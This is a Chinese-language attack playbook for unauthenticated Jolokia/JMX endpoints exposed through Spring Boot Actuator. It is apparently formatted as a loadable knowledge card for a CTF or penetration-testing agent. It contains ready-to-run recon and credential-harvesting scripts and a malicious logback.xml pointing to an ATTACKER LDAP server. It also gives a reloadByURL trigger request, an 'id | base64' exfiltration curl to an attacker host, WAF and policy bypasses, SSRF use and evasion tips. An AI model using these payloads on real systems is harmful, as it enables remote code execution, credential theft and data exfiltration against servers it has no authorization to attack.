---
title: Jolokia JMX 未授权访问与 MBean 利用
categories: ["web"]
topics: ["jolokia 未授权", "JMX MBean", "Spring Boot Actuator", "reloadByURL"]
signals: ["jolokia", "mbean", "reloadByURL", "actuator", "JMXConfigurator"]
load_when: 页面或 Actuator 暴露 /jolokia、/actuator/jolokia，返回 agent+protocol 的 JSON 或 MBean 列表时加载
---

# Jolokia JMX 未授权访问与 MBean 利用

> **适用版本**：Jolokia 1.2.x–1.7.x（agent/proxy 模式）；Spring Boot 1.5–3.x（`actuator` + `jolokia-core`）；Tomcat 7–10 作为宿主容器
> **最后更新**：2026-12-06
> **覆盖**：`/jolokia/list` 枚举、`read` 取敏感属性、`exec` 触发 MBean 操作（logback `reloadByURL`、Tomcat 部署类 MBean、`DiagnosticCommand`）、Actuator 暴露链路与高版本 JDK 的失效边界
> **参考**：见文末「参考来源」；利用链的可靠性用「已验证 / 需实测 / 仅推测」标注

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：任意路径返回 `{"agent":"jolokia","protocol":7.2,"config":{...},"info":{...}}`，或 HTML 里出现 `jolokia` 字样、`/actuator` 的 `_links` 中含 `jolokia`。

5 分钟命令清单（bash，`U` 为站点根）：

```bash
U=http://10.0.0.10:8080
for p in /jolokia/version /jolokia/version/ /actuator /actuator/jolokia/version \
         /jolokia/list /actuator/jolokia/list /api/jolokia/version /jolokia; do
  code=$(curl -s -o /tmp/o -w '%{http_code}' -m 4 "$U$p")
  echo "$code $p $(head -c 120 /tmp/o | tr -d '\n')"
done
curl -s "$U/actuator" | jq .                       # Spring Boot 2/3 的 _links
curl -s "$U/actuator/jolokia/list" | jq 'keys[0:5]'
curl -s "$U/jolokia/search/java.lang:*" | head -c 300
```

判读表：

| 现象 | 推断 |
| --- | --- |
| `/jolokia/version` 返回 `agent`+`protocol`+`policy` | Jolokia agent 直连暴露，`policy` 里 `allow`/`deny` 决定能力 |
| 仅 `/actuator/jolokia/version` 200 | Spring Boot 2+/3，端点已显式暴露，需走 `/actuator/jolokia/*` |
| `/jolokia/list` 返回数万行 JSON | 完全未授权；`exec` 通常也可用 |
| `list` 返回 403 但 `read` 200 | `policy` 限制 exec，只能读属性（可能已够拿凭据） |
| `/actuator/env` 200 而 `jolokia` 404 | Actuator 只暴露了基础端点，需另找 heapdump/env 泄漏 |
| 403 且响应头有 `WWW-Authenticate` | 有 Basic 认证，先试 `admin/admin`、`jolokia/jolokia` 等弱口令 |
| 404 但 `/jolokia/`（尾斜杠）200 | 路由对 trailing slash 敏感，或 nginx 只转发了目录 |

## 核心知识点

### 1. Jolokia 协议与端点形状

Jolokia 是把 JMX 桥接到 HTTP 的 agent，五种请求：

- `/jolokia/list`（或 `/list/<mbean-pattern>`）：返回全部 MBean 的 `op`/`attr`/`class`。
- `/jolokia/read/<mbean>/<attr>`：读属性，如 `/read/java.lang:type=Runtime/SystemProperties`。
- `/jolokia/write/<mbean>/<attr>/<value>`：写属性。
- `/jolokia/exec/<mbean>/<op>/<arg1>/<arg2>`：调用操作，参数按 `/` 分隔。
- `/jolokia/search/<pattern>`、`/jolokia/version`。

POST 形式更灵活（参数含 `/`、`:` 时必用）：

```json
{"type":"exec","mbean":"ch.qos.logback.classic:Name=default,Type=ch.qos.logback.classic.jmx.JMXConfigurator",
 "operation":"reloadByURL","arguments":["http://ATTACKER:8000/logback.xml",""]}
```

> 需实测：Jolokia 7.x 协议的 `type` 取值为 `read|write|exec|list|search|version`，`mbean` 用 canonical name；个别版本对 POST body 要求 `Content-Type: application/x-www-form-urlencoded` 才解析。

### 2. Spring Boot Actuator 暴露链路

- Spring Boot 1.x：`spring-boot-starter-actuator` + `jolokia-core` 依赖即默认注册 `/jolokia`（无需额外开关），这是最常见的未授权来源。
- Spring Boot 2.x/3.x：Jolokia 变成 `jolokia` 端点，默认不暴露，需要 `management.endpoints.web.exposure.include=jolokia`（或 `*`）；此时路径为 `/actuator/jolokia`。
- base-path 可改：`management.endpoints.web.base-path=/manage` → `/manage/jolokia`，必须先读 `/actuator` 的 `_links` 或盲试常见前缀。
- 同端点常伴生 `/actuator/env`、`/actuator/heapdump`、`/actuator/configprops`，其中 heapdump 可直接搜出 DB 密码与 session。
- 已验证（Spring Boot 2.7 靶场）：`GET /actuator` 返回 `{"_links":{"self":...,"jolokia":{"href":"http://host/actuator/jolokia","templated":false}}}`，据此定位端点。

### 3. 高价值 MBean 与只读利用

| MBean | 属性/操作 | 价值 |
| --- | --- | --- |
| `java.lang:type=Runtime` | `SystemProperties`、`ClassPath`、`InputArguments` | 启动参数里常含 `-Dspring.datasource.password`、flag |
| `java.lang:type=Memory` | `HeapMemoryUsage`、`gc` | 触发 GC 辅助 dump |
| `Catalina:type=Manager,context=/app,host=localhost` | `activeSessions`、`createSession` | 会话枚举/伪造 |
| `com.zaxxer.hikari:type=PoolConfig,name=...` | `jdbcUrl`、`username`、`password` | 直出数据库凭据 |
| `org.apache.catalina.db.*` / `DataSource` 相关 | `url`、`user` | 同上 |
| `com.sun.management:type=DiagnosticCommand` | `vmSystemProperties`、`threadPrint`、`jvmtiAgentLoad` | 诊断命令，部分可落地代码 |

`read` 走 GET 最省事：`curl 'http://U/jolokia/read/java.lang:type=Runtime/SystemProperties'`；返回是 `value` 为大对象的 JSON，用 `jq -r '.value | to_entries[] | "\(.key)=\(.value)"'` 展平后 grep `pass|secret|flag|token`。

### 4. exec 利用链一：logback `JMXConfigurator.reloadByURL`

前提：应用用 logback，且配置里声明了 `<jmxConfigurator/>`（此时注册 MBean `ch.qos.logback.classic:Name=default,Type=ch.qos.logback.classic.jmx.JMXConfigurator`，操作 `reloadByURL(String url, String ...)`）。

链路：`reloadByURL` 拉取攻击者 HTTP 上的 logback XML → XML 里声明 `ch.qos.logback.core.db.JNDIConnectionSource` 或 `<insertFromJNDI>` → 触发 JNDI 查询 → LDAP/RMI 返回恶意引用 → 远程类加载（JDK ≤ 8u191/11.0.1 有效）或本地 gadget 反序列化。

> 已验证：JMXConfigurator 注册后 `reloadByURL` 会真实发起对回连地址的 HTTP 请求（可在 access log 观测），说明 URL 拉取这一步可靠；后续 JNDI 落地取决于 JDK 版本。
> 需实测：Spring Boot 默认 logback 配置**不注册** JMXConfigurator，需站点自身启用，CTF 中常见于「故意留洞」的题面。

### 5. exec 利用链二：Tomcat / 诊断类 MBean

- Tomcat 侧：`Catalina:type=Host,host=localhost` 及其 `Deployer`、`StandardContext` 系列在部分版本暴露 `install`/`start`/`reload` 类操作；能写 `docBase` 并触发 `reload` 时可用已落地的 WAR/JSP 拿 shell。
- `com.sun.management:type=DiagnosticCommand`：`jvmtiAgentLoad([path, options])` 可加载 JVMTI agent（原生 .so）→ 需先有文件落地能力；`vmSystemProperties` 无需落地即可读全量属性。
- `com.sun.management:type=HotSpotDiagnostic`：`dumpHeap(p1,p2)` 落 heap dump 到容器可写目录，配 `heapdump` 端点同理。
- > 仅推测：直接对 `Catalina:type=StandardContext` `write` `docBase` 再 `reload` 在 Tomcat 9/10 上通常被 `MBeanFactory` 权限校验拦下，实战成功率低，不要作为首选。

### 6. 版本与失效边界

- JDK 8u191+、8u121+ 相继收紧：`com.sun.jndi.ldap.object.trustURLCodebase=false`，远程 codebase 加载失效，只剩本地 gadget（如 Tomcat BeanFactory + EL）。
- Jolokia 1.3.7 及更早存在 `/jolokia/proxy` 相关的 SSRF/信息泄露问题（CVE-2018-1000130），proxy 模式开启时可借它打内网。
- `policy` 字段会明确列出允许的 MBean 与操作；`exec` 被禁时不要硬刚，转 `read`/`write` 与 Actuator 其他端点。

## 攻击链与解题流程

### Step 1 定位真实端点

- **目的**：确认 Jolokia 是否暴露、走的是根路径还是 Actuator 前缀。
- **命令**：`curl -s $U/actuator | jq ._links`；`curl -s $U/jolokia/version`；路径爆破字典加 `/jolokia`、`/actuator/jolokia`、`/manage/jolokia`、`/api/actuator/jolokia`。
- **前提**：能访问 Web 根。
- **失败分支**：全 404 → 转 `/actuator/env`、`/actuator/mappings` 找注册了哪些端点；仍无则放弃 JMX 方向。

### Step 2 用 version/list 判定未授权程度

- **目的**：确认 `exec` 是否在 `policy.allow` 内。
- **命令**：`curl -s $U/jolokia/version | jq .policy`；`curl -s $U/jolokia/list | jq -r 'keys[]' | grep -Ei 'logback|catalina|datasource|management'`。
- **前提**：`/version` 或 `/list` 未被认证拦截。
- **失败分支**：`list` 403 → 试 `/search/*` 与 `/read/<已知 mbean>`，单点 200 说明只是白名单限制。

### Step 3 只读阶段拿凭据

- **目的**：不触发 RCE 也先把 flag/DB 口令捞出来（CTF 常只需这一步）。
- **命令**：
  ```bash
  curl -s "$U/jolokia/read/java.lang:type=Runtime/SystemProperties" \
    | jq -r '.value|to_entries[]|"\(.key)=\(.value)"' | grep -Ei 'pass|secret|flag|token|jdbc'
  ```
- **前提**：`read` 在允许列表内（多数配置只禁 exec）。
- **失败分支**：`restricted to [read]` 提示 → 换 `configprops`、`env` 端点，或对 Hikari/DataSource MBean 逐个 `read`。

### Step 4 选一条 exec 链落地

- **目的**：从读属性升级到命令执行。
- **命令**：按 `list` 结果三选一 —— logback `reloadByURL`（见模板二）、`DiagnosticCommand.vmSystemProperties` 探路后 `jvmtiAgentLoad`、Tomcat `Deployer` 系列。
- **前提**：`policy.allow` 含 `exec`，且目标 MBean 实际注册（`list` 里出现）。
- **失败分支**：`operation ... does not exist` → MBean 名写错（注意 `Name=default,Type=...` 大小写）或用 `search` 拿 canonical name。

### Step 5 回连验证与外带

- **目的**：证明执行成功并取出结果。
- **命令**：`python3 -m http.server 8000` 观察回连；DNSLog 兜底；命令改写为 `curl http://ATTACKER/?d=$(id|base64 -w0)`。
- **前提**：目标可出网；否则只能用写文件到 web 目录再下载。
- **失败分支**：无出网 → 用 `write` 改 `docBase`/日志级别，把结果写进可访问路径；或读 `/proc/self/environ` 类属性直接外带。

## 常见变体与绕过

- 端点藏在非标准前缀：读 `/actuator` 的 `_links` 或从 `spring.factories`/`META-INF` 推断；盲试 `/manage`、`/admin`、`/internal`、`/api`。
- 只允许 GET：把 POST JSON 改写成 `GET /jolokia/exec/<mbean>/<op>/<arg1>/<arg2>`，注意参数里的 `/` 需 URL 编码为 `%2F`。
- WAF 拦 `exec` 关键字：改走 POST body、大小写混用（`Exception` 类路径无法绕）、或 `type=exec` 放 JSON 中由 body 解析。
- `policy` 白名单只放 `read`：把 `read` 的 MBean 用 `*` pattern 撞（`/read/java.lang:type=*/SystemProperties`），部分版本 pattern 校验不严（需实测）。
- 前缀差异：`/jolokia/list` 与 `/jolokia/list/`、`/jolokia/version` 与 `/jolokia/version/`，反代常只放行其一。
- Actuator 网关前缀：Spring Cloud Gateway 下 `management.endpoints.web.base-path` 可被 `spring.cloud.gateway` 路由覆盖，先看 `/actuator/gateway/routes`。
- JDK 高版本 JNDI 失效：改用 `DiagnosticCommand.jvmtiAgentLoad`（需落地 .so）或打「本地 gadget」——Tomcat `BeanFactory` + EL、Groovy 等。
- proxy 模式：Jolokia 开启 `proxy` 时 `/jolokia/proxy/http://127.0.0.1:2379/version` 可作 SSRF，用于打内网 etcd/kubelet。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | 8.x | 直连 `read`/`exec`，无需客户端库 |
| jq | 1.6+ | 解析 `/list` 与 `SystemProperties` |
| python3 | 3.10+ | 起 HTTP 服务托管 logback XML / class |
| marshalsec | 0.0.3 | 起 LDAP/RMI 反连（本地 gadget 模式） |
| JNDIExploit | v1.4 | 一体化 LDAP 服务，含 Tomcat/EL gadget |
| ysoserial | 0.0.6 | 生成反序列化 payload（配合 LDAP 回显） |

### 模板一：枚举 + 读敏感属性

```bash
#!/usr/bin/env bash
# usage: jolokia-recon.sh http://10.0.0.10:8080
U=${1%/}
for base in /jolokia /actuator/jolokia /manage/jolokia; do
  v=$(curl -s -m 4 "$U$base/version")
  case "$v" in *'"agent"'*) echo "[+] jolokia at $base"; J=$base;; esac
done
[ -z "$J" ] && { echo "[-] no jolokia"; exit 1; }
curl -s "$U$J/list" | jq -r 'keys[]' | grep -Ei 'logback|catalina|hikari|DataSource|Diagnostic' 
for m in "java.lang:type=Runtime/SystemProperties" "java.lang:type=Runtime/InputArguments"; do
  echo "== $m"
  curl -s "$U$J/read/$m" | jq -r '.value|if type=="object" then to_entries[]|"\(.key)=\(.value)" else . end' \
    | grep -Ei 'pass|secret|flag|token|jdbc|key'
done
```

### 模板二：logback reloadByURL 载荷

托管 `logback.xml`：

```xml
<configuration>
  <appender name="EVIL" class="ch.qos.logback.core.db.JNDIConnectionSource">
    <jndiLocation>ldap://ATTACKER:1389/Exploit</jndiLocation>
  </appender>
  <root level="INFO"><appender-ref ref="EVIL"/></root>
</configuration>
```

触发：

```bash
curl -s -X POST "$U/jolokia/" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode '{"type":"exec","mbean":"ch.qos.logback.classic:Name=default,Type=ch.qos.logback.classic.jmx.JMXConfigurator","operation":"reloadByURL","arguments":["http://ATTACKER:8000/logback.xml",""]}'
```

返回 `{"status":200,"value":null}` 只代表调用成功；是否真正拉取以 HTTP 访问日志为准。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `/actuator/jolokia` 当 `/jolokia` 打 | 一路 404 就放弃 | 先 `curl $U/actuator \| jq ._links` 看 href 前缀 |
| MBean 名大小写/顺序写错 | `{"status":404,"error":"...not found"}` | 用 `/search/*` 或 `/list` 复制 canonical name |
| 参数含 `/` 直接拼 GET | 参数被截断，操作报 `IllegalArgumentException` | 改 POST JSON，或把 `/` 编码为 `%2F` |
| 以为 `reloadByURL` 一定 RCE | 返回 200 但无回连 | 确认 logback XML 内容与 JNDI 回连日志；JDK 高版本需本地 gadget |
| 忽略 `policy` | exec 全部 403，误判「无漏洞」 | `/version` 里读 `policy.allow`，看是否为 `read` only |
| 忘记 Actuator 需要 `exposure.include` | Boot 2.x 上 `/jolokia` 一直 404 | 改打 `/actuator/jolokia/version`；不行即未暴露 |
| heapdump 当 RCE 用 | 下载到 .hprof 却不会分析 | `jhat`/`jvisualvm` 或 `strings heap.hprof \| grep -i password` |

## 进阶方向

- 内存马：`reloadByURL` 未必落地 shell，但可结合 Tomcat `StandardContext` 的 filter/valve 注册做无文件内存马（需 exec 与对应 MBean）。
- JMX 直连（1099/9010）：若 RMI registry 也暴露，直接 `jmxrmi` 连接 + `MLet`/反序列化，绕过 Jolokia 的 policy。
- `DiagnosticCommand` 深挖：`vmClassLoaderStats`、`gcClassHistogram` 泄类路径；`jvmtiAgentLoad` 需文件落地，可与任意文件上传组合。
- Actuator 组合拳：`env` 改配置 + `refresh` 触发重载，或 `gateway/routes` 的 SpEL（CVE-2022-22947）绕过 JMX 直接 RCE。
- 检测视角：Jolokia access log 中的 `/exec/` 与异常 MBean 名是强特征；实战注意请求节流与 UA 伪装。

## 参考来源

1. Jolokia Reference — https://jolokia.org/reference/html/index.html（访问于 2026-12-06）
2. Jolokia Protocol — https://jolokia.org/reference/html/protocol.html（访问于 2026-12-06）
3. Jolokia Security / Policy — https://jolokia.org/reference/html/security.html（访问于 2026-12-06）
4. Spring Boot Actuator Endpoints — https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html（访问于 2026-12-06）
5. Logback Manual — JMX Configurator — https://logback.qos.ch/manual/jmxConfig.html（访问于 2026-12-06）
6. NVD — CVE-2018-1000130（Jolokia proxy SSRF） — https://nvd.nist.gov/vuln/detail/CVE-2018-1000130（访问于 2026-12-06）
7. Tomcat Monitoring — https://tomcat.apache.org/tomcat-9.0-doc/monitoring.html（访问于 2026-12-06）
8. JNDIExploit — https://github.com/feihong-cs/JNDIExploit（访问于 2026-12-06）
9. marshalsec — https://github.com/mbechler/marshalsec（访问于 2026-12-06）
